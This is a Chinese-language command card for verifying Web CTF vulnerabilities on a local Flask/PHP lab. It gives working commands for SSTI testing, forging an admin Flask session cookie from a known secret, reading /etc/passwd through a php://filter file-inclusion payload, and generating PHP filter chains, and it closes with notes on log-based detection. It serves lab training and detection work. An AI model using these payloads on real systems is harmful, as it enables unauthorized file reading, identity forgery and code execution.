# Web CTF 本地验证命令卡（R-CTF-21）

- 服务：本地 Flask/PHP Web 靶场 ｜ 端口：本地回环测试端口（示例使用 `<PORT>`） ｜ 动作：验证参数反射、SSTI、会话签名伪造、PHP 文件包含与 filter chain 生成 ｜ 工具：`python3`、Flask、`curl`、`php`、`php_filter_chain_generator.py` ｜ 适用系统与版本：Linux x86-64；Python 3、Flask 3.1.3、PHP 8.4.27；仅本地回环靶场 ｜ 前提：已启动授权靶场；知道 Flask 测试应用 secret 或 PHP include 点；输出仅用于 CTF 验证 ｜ 占位符：`<BASE_URL>`、`<PORT>`、`<PHP_ROOT>`、`<SECRET>`、`<COOKIE>`、`<PHP_FILTER_CHAIN_GENERATOR>`、`<CHAIN_PAYLOAD>`、`<NAME>` ｜ 证据状态：靶场实测

## Flask 参数与 SSTI

`curl -s "<BASE_URL>/hello?name=<NAME>"`
条件：需要确认 Flask 路由是否将查询参数按普通文本回显，作为 SSTI 对照基线时使用；`<BASE_URL>` 指向本地靶场地址。
作用：发送 GET 请求并打印响应；本机实测 `/hello?name=test` 返回 `hello test`，用于确认模板正常渲染且无额外转义。
`curl -s -G --data-urlencode "name={{7*7}}" "<BASE_URL>/ssti"`
条件：路由把 `name` 传入 `render_template_string` 等模板引擎、需要验证表达式是否被服务端求值时使用；`-G` 把数据编码为查询串，`--data-urlencode` 避免花括号/空格被 shell 误处理。
作用：发送 SSTI 测试表达式并观察渲染结果；本机实测响应为 `hello 49`，说明 `{{7*7}}` 在模板中被求值。

## Flask 会话伪造与 PHP 文件包含

`python3 -c "from flask import Flask; from flask.sessions import SecureCookieSessionInterface; app=Flask(__name__); app.secret_key='<SECRET>'; s=SecureCookieSessionInterface().get_signing_serializer(app); print(s.dumps({'user':'admin'}))"`
条件：已知测试 Flask 应用 `secret_key`、需要验证会话 cookie 是否仅由客户端签名而无服务端状态校验时使用；只在本地靶场测试。
作用：使用 Flask 的会话签名器生成 `{"user":"admin"}` 的 cookie 值；本机实测 `forge_session.py` 采用同一接口生成 cookie，随后以该 cookie 请求 `/me` 返回 `user=admin`。
`curl -s -b "session=<COOKIE>" "<BASE_URL>/me"`
条件：已获得目标靶场签名的 session cookie，需要确认伪造身份是否被服务端接受时使用。
作用：携带指定 `session` cookie 访问受保护路由；本机实测 `/me` 返回 `user=admin`，证明应用仅验证签名而未绑定其他会话信息。
`php -S 127.0.0.1:<PORT> -t <PHP_ROOT>`
条件：已有本地 PHP 靶场目录并需要启动内置服务器进行文件包含测试时使用；仅监听回环地址。
作用：启动 PHP 开发服务器；本机实测 PHP 8.4.27 可正常提供 `?page=` 路由，后续 curl 请求由该进程处理。
`curl -s "http://127.0.0.1:<PORT>/?page=php://filter/convert.base64-encode/resource=/etc/passwd"`
条件：本地 PHP 页面把 `page` 参数用于 `include`/`require` 且允许 `php://filter` 包装器时使用；测试目标应为受控靶场或本地测试文件。
作用：通过 base64 filter 读取目标文件并输出编码内容；本机实测返回以 `cm9vdDp4OjA6MDpyb290...` 开头的 Base64 字符串，解码后为 passwd 内容。
`python3 <PHP_FILTER_CHAIN_GENERATOR> --chain "<?php echo 49; ?>"`
条件：已获取 synacktiv 的 `php_filter_chain_generator.py`，需要在无文件上传但存在本地文件包含的场景中构造 PHP filter chain 载荷时使用；仅用于授权靶场。
作用：生成由一串 `php://filter/...` 转换组成的链式 payload；本机实测该脚本可输出数千字节的 chain（包含说明行和链本身）。链在 PHP include 点的实际执行受版本、包装器长度和 URL 编码影响，本机验证了基础 base64 filter，链式执行的完整利用需在目标环境中复核。

## 预期输出与失败分支

- Flask `/hello` 返回纯文本 `hello <name>` 仅说明参数回显；`/ssti` 对 `{{7*7}}` 返回 `hello 49` 才能说明模板表达式被求值。若被转义为 `{{7*7}}` 文本，应检查模板上下文、输入编码和服务端过滤。
- Flask 会话 cookie 由 `SecureCookieSessionInterface` 使用 `secret_key` 签名；不知道正确 secret 时生成的 cookie 会被拒绝或导致会话为空。使用 `python3` 单行命令时要确保 shell 引号正确传递 `{{`、`}}` 和字典字面量，可改用临时脚本或 heredoc。
- PHP 文件包含返回空响应时，检查 `php://filter` 是否被 `allow_url_include`/`allow_url_fopen` 策略或应用过滤；base64 输出需再执行 `base64 -d` 才能阅读。`php_filter_chain_generator.py` 输出链很长，直接放在 URL 中可能超长，应使用 POST、分块或本地测试确认服务器 URL 长度限制。
- 本机对 filter chain 的完整执行测试受 shell 引号和 PHP CLI 输出干扰，因此卡片只给出生成命令和“基础 filter 已实测”的结论；目标环境中应检查链执行结果、PHP 版本兼容性和 wrapper 大小限制，不要凭生成成功直接断定远程代码执行。
- 本地靶场启动前确认端口未占用；`php -S` 只适合测试，不是生产 Web 服务器。`curl` 默认不跟随重定向，需要查看跳转时增加 `-L` 并确认目标仍在授权范围。

## 对应检测观测

- Web 服务器访问日志可看到 `/hello`、`/ssti`、`/me` 等请求和 URL 编码参数；带 `{{7*7}}`、`php://filter` 或超长 `php://filter/convert.iconv...` 链的请求是明显的测试/攻击特征。
- Flask SSTI 求值会在服务端产生模板渲染和可能的异常栈；会话伪造表现为携带有效签名但身份与原始登录用户不一致的 cookie，应结合登录日志、User-Agent 和来源 IP 审计。
- PHP filter 读取会留下对目标文件的访问记录和内建服务器日志；若链式 payload 成功执行，可能伴随 PHP 进程的异常 include、系统调用或输出内容。检测应对可疑 `php://` 包装器、`base64-encode`、连续 `convert.iconv` 参数和超长查询串设置规则，并结合 [Windows/Linux Web 日志分析](../../../Linux/Linux攻击面/README.md) 类材料核对。

## 来源与许可

- 项目自行补写，MIT 许可；命令依据 Flask 3.1.3、Python 3、curl、PHP 8.4.27 和 `php_filter_chain_generator.py` 在本地回环靶场上的实测/核对结果整理。
- Flask 为 BSD-3-Clause，PHP 为 PHP License，`php_filter_chain_generator.py` 遵循 synacktiv 仓库许可；卡片中的示例口令、cookie 和路径均为测试占位符。
